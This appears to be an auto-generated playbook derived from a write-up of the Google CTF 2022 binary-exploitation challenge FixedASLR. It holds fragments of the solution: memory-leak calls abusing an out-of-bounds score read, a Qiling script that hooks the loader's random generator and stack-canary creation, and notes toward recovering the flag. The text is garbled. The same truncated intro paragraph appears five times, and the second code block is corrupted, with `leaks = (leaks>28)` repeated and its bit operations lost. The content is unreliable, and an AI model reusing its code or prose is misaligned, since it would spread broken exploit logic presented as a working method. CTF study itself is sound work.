# FixedASLR

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EBE4280249B9B399`
> Repository: nobodyisnobody/write-ups
> Original path: Google.CTF.2022/pwn/FixedASLR/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Google.CTF.2022/pwn/FixedASLR/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Google.CTF.2022
**Difficulty:** 

## Description

was a pwn challenge from Google CTF 2022 edition. I played it with Water Paddler, as a pwner. A very interesting and well made challenge. we were provided with a binary named loader, and 7 object files, named: basic.o debug.o game.o guard.o main.o res.o syscalls.o So, For the glory of the almighty PWN Spirit in the sky, I will try to make a more detailed write-up than usual. so let's start at the beginning (as a *beginning* is a very delicate time) 1. ### Loader binary inner working. so let's start analyzing the loader binary working: As we can see in the pic above, it is a non-PIE executable (so mapped at address 0x400000), with no more protections except stack non executable. let's have a

## Concept

was a pwn challenge from Google CTF 2022 edition. I played it with Water Paddler, as a pwner. A very interesting and well made challenge. we were provided with a binary named loader, and 7 object files, named: basic.o debug.o game.o guard.o main.o res.o syscalls.o So, For the glory of the almighty PWN Spirit in the sky, I will try to make a more detailed write-up than usual. so let's start at the beginning (as a *beginning* is a very delicate time) 1. ### Loader binary inner working. so let's start analyzing the loader binary working: As we can see in the pic above, it is a non-PIE executable (so mapped at address 0x400000), with no more protections except stack non executable. let's have a

## Objective

Reproduce the documented solution for FixedASLR and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- FixedASLR
- FixedASLR** (command 2)
- FixedASLR** (command 3)

## Tools

python, pwntools, gdb, checksec, file, sage

## Phases

### analysis: **FixedASLR**

was a pwn challenge from Google CTF 2022 edition. I played it with Water Paddler, as a pwner. A very interesting and well made challenge. we were provided with a binary named loader, and 7 object files, named: basic.o debug.o game.o guard.o main.o res.o syscalls.o So, For the glory of the almighty PWN Spirit in the sky, I will try to make a more detailed write-up than usual. so let's start at the beginning (as a *beginning* is a very delicate time) 1. ### Loader binary inner working. so let's st

```python
# leak memory zone mappings (and so 72 bits of LFSR output)
leak1 = see_score(0x200) - 0x2060
print("LEAK1: " + hex(leak1))
leak2 = see_score(-1017) - 0x1000
print("LEAK2: " + hex(leak2))
leak3 = see_score(-1019) - 0x1000
print("LEAK3: " + hex(leak3))
leak4 = see_score((leak3 - leak1 - 0x2000 + 8)>>3) - 0x119c
print("LEAK4: " + hex(leak4))
leak5 = see_score((leak3 - leak1 - 0x2000 + 0x2000)>>3) - 0x1000
print("LEAK5: " + hex(leak5))
leak6 = see_score((leak4 - leak1 - 0x2000 + 0x38)>>3) - 0x10ba
print("LEAK6: " + hex(leak6))
```

### analysis: **FixedASLR** (command 2)

was a pwn challenge from Google CTF 2022 edition. I played it with Water Paddler, as a pwner. A very interesting and well made challenge. we were provided with a binary named loader, and 7 object files, named: basic.o debug.o game.o guard.o main.o res.o syscalls.o So, For the glory of the almighty PWN Spirit in the sky, I will try to make a more detailed write-up than usual. so let's start at the beginning (as a *beginning* is a very delicate time) 1. ### Loader binary inner working. so let's st

```python
# reorder 12bits output from each ASLR to a 64bit value
leaks = (leak1>>28)
leaks = (leaks>28)
leaks = (leaks>28)
leaks = (leaks>28)
leaks = (leaks>28)
leaks = (leaks>36)&0xf
```

### analysis: **FixedASLR** (command 3)

was a pwn challenge from Google CTF 2022 edition. I played it with Water Paddler, as a pwner. A very interesting and well made challenge. we were provided with a binary named loader, and 7 object files, named: basic.o debug.o game.o guard.o main.o res.o syscalls.o So, For the glory of the almighty PWN Spirit in the sky, I will try to make a more detailed write-up than usual. so let's start at the beginning (as a *beginning* is a very delicate time) 1. ### Loader binary inner working. so let's st

```python
import sys
from struct import *

sys.path.append("..")
from qiling import *
from qiling.const import QL_VERBOSE
from unicorn.unicorn_const import UC_MEM_WRITE
from unicorn.unicorn_const import UC_MEM_READ

def myhook(ql: Qiling) -> None:
  print('asked for '+str(ql.arch.regs.rdi)+' bits of random')

def canary_gen(ql: Qiling) -> None:
  print('canary generated = '+hex(ql.arch.regs.rdi))

def myhook_ret(ql: Qiling) -> None:
  print('LFSR returned: '+hex(ql.arch.regs.rax))

def getrandom(ql: Qiling) -> None:
  buff = ql.unpack64(ql.mem.read(ql.arch.regs.rdi, 8))
  print('syscall getrandom returned: '+hex(buff))

def my_sandbox(path, rootfs):
    ql = Qiling(path, rootfs, verbose=QL_VERBOSE.OFF)
    ql.hook_address(myhook, 0x40146c)
    ql.hook_address(myhook_ret, 0x4014ad)
    ql.hook_address(canary_gen, 0x401064)
    ql.hook_address(getrandom, 0x401296)
    ql.run()

if __name__ == "__main__":
    my_sandbox(["./examples/rootfs/x8664_linux/bin/loader"], "./examples/rootfs/x8664_linux")
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Google.CTF.2022/pwn/FixedASLR/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Google.CTF.2022/pwn/FixedASLR/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
